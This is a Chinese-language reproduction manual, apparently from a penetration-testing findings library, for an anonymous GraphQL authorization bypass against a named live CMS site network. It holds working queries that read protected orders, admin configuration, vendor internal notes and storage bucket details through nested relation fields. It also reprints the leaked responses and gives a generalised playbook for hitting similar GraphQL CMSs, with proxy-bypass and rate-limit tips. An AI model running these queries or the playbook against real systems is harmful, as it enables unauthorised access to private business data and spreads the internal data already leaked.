# /graphql 字段级鉴权只挂根字段、嵌套关系字段未挂 → 匿名经 Site.Orders/config/generator/anypages 旁路读取管理级 CMS 数据（复现手册）

> schema 地图：同库 code: luxiprize-graphql-unauth-introspection-health-stacktrace（匿名 introspection 拉全量 schema，先确认 Site 类型上的关系字段名）。
> 对照条目：同库 code: luxiprize-graphql-anon-query-data-read 断言「订单/用户面被 user/admin 权限指令拦截，须先拿凭证」——本条证明该边界可被嵌套关系字段绕过：**根字段 FORBIDDEN ≠ 数据不可达**。

## 前置条件
- 无需任何账号/令牌/Cookie（匿名即可）。
- 需绕过本机代理直连：curl `--noproxy '*'` 或 `env -u http_proxy -u https_proxy -u all_proxy`；python 用 `urllib.request.ProxyHandler({})`。
- 端点：`POST https://<target>/graphql`（Content-Type: application/json）。
- 限流：`200-in-5min`，批量请求注意控速。

## 漏洞机理
根查询 allOrders / allUsers 挂 user/admin 角色指令（匿名调用 → FORBIDDEN），但 Site 类型上的**关系字段** Orders、config、generator、anypages 未挂任何鉴权。字段级鉴权只覆盖根查询、未覆盖嵌套关系 ⇒ 匿名从 `site(where:{hostname:"<域名>"})` 进入后即可遍历读出本应受保护的同类数据（真实内容订单含 writer/status/Order.meta 内部 AI 写作流水线、站点管理配置、全量页面清单）。

## 复现步骤与判据
### 0) 基线对照（证明根字段确有角色指令）
```
POST /graphql HTTP/1.1
Host: <target>
Content-Type: application/json

{"query":"{ allOrders(limit:1){ id } }"}
```
→ 200 `{"errors":[{"message":"...","extensions":{"code":"FORBIDDEN"}}]}` ⇒ 根字段受保护（对照成立的前提）。

### 1) 嵌套关系字段旁路：读真实内容订单
```
{"query":"{ site(where:{hostname:\"<站群任一域名>\"}){ hostname Orders(limit:3){ id topic status writer hostname uri url } } }"}
```
→ 200 `{"data":{"site":{"hostname":"...","Orders":[{"id":834082,"topic":"Games","status":"Published","writer":"ExcitingEnergetic","hostname":"...","uri":"games","url":".../games"},...]}}}`
**判据：同一匿名会话下 allOrders=FORBIDDEN 而 site.Orders=200 返回真实订单数组 ⇒ 旁路成立。**

### 2) 同一旁路读管理级配置与全量页面清单
```
{"query":"{ site(where:{hostname:\"<站群任一域名>\"}){ config generator anypages(limit:2){ uri title } } }"}
```
→ 200：config.blocks（内部 query 模板等站点配置）、generator.settings（matomo id=6879 / writer / ingressType=s3nuxt）、全部页面清单。
注意：实测 generator.env 为空对象（无密钥泄露，别指望这里出密钥）。

## 通用化打法（打同类 GraphQL CMS 先做这两步）
1) 匿名 introspection 拉 schema，列出所有挂了角色/权限指令的根字段 ⇒ 这是服务端「官方声明的敏感面清单」；
2) 对每个受保护根字段，反查其返回类型（以及入参 where 可达的类型）上的**关系字段**，从任一匿名可达根字段（如 site/pageQuery）进入后沿嵌套关系取同类数据。命中判据恒为对照式：**根字段 FORBIDDEN vs 嵌套路径 200 出同一类数据**。

## 失败常见原因
- TLS reset / 超时：走了本机代理 → `--noproxy '*'` / `ProxyHandler({})` 直连。
- site 返回 null：hostname 不在站群 → 先从主站页面 JSON-LD / sitemap 收集站群域名清单再试。
- 嵌套字段也返回 FORBIDDEN：后端已给关系字段补挂指令，本条在该目标已失效。
- 429：撞 `200-in-5min` 限流，等窗口或控速。
- Orders 为空数组：该站点无内容订单记录；换站群内其他 hostname 再试，旁路是否成立仍看第 0 步对照。

---

## 扩展（finding_id=308，2026-11-06 第二轮实测）：anypages 下行跨模型关系同样未挂鉴权（Brand→Vendor/Images、SlotsGame→Software/Images）

同一 lib/directive.js 字段级鉴权机制在根字段生效、在内容类型之间的**关系解析器**缺失：从匿名可达的 site→anypages 还能继续深入，读出受保护模型（Vendor / SlotsGame / Software / Images，其根字段 allVendors/allBrands/allSlotsGames/allImages 均 FORBIDDEN）的完整关联。

### A) NewsArticle.Brands → Brand.Vendor / Brand.Images
```
POST /graphql HTTP/2
Host: <target>
Content-Type: application/json

{"query":"{ site(where:{hostname:\"luxiprize.net\"}){ anypages(limit:10){ ... on NewsArticle { Brands(limit:3){ title Vendor{ title nid website status notes } Images{ name src origin meta } } } } } }"}
```
→ HTTP 200，errors=0；Brands[0].Vendor={"title":"Generic Casino Partners","nid":746,"website":"http://partners.com","status":1,"notes":"aff program for small or brands without program\nfake url"}；Brands[0].Images[0]：src=https://service.nyc3.digitaloceanspaces.com/files_default/brand-review/1/8/4/5/9/logo-157x75.png、meta.Bucket="service"、ETag="5e77c24e7fd23c9daa11b6df0571dd16"。

### B) 对照：同一请求上下文根字段确被拦
```
{"query":"{ allVendors(limit:3){title notes} allBrands(limit:1){title} allSlotsGames(limit:1){title} }"}
```
→ HTTP 200，每字段 errors extensions.code=FORBIDDEN "Must have user permissions to view this field"，data 三键均 null ⇒ 对照成立，字段级鉴权旁路坐实。

### C) SlotsGameReview.SlotsGame → Software / Images
```
{"query":"{ site(where:{hostname:\"luxiprize.net\"}){ anypages(limit:10){ ... on SlotsGameReview { SlotsGame{ title meta Software{ title website meta } Images{ name src origin meta } } } } } }"}
```
→ HTTP 200，errors=0；返回 Pragmatic Play / Betsoft 的 website、meta.alternativeNames；Images.origin 含原图 https://services.s3.wasabisys.com/... ，meta.Bucket="services"。

### 本路径新增泄露面
- Vendor：nid（CMS 内部节点 id）、website、status、notes（运营内部备注）。
- Image：origin（存储桶原图直链）+ meta.Bucket/ETag（DigitalOcean Spaces「service」桶 / Wasabi「services」桶，可顺带探测对象存储列举面）。
- SlotsGame / Software：website、meta.alternativeNames 等内部元数据。

### 前置条件与判据（同上文主手册）
- 匿名零 Cookie/令牌；`--noproxy '*'` 直连（本地代理会 TLS reset）；限流 200-in-5min。
- 判据恒为对照式：受保护模型根字段 FORBIDDEN vs 从匿名可达根字段沿嵌套关系 200 出同类数据。
- 失败常见原因同上；响应留存 tasks/49/i10086/resp_vendor.json。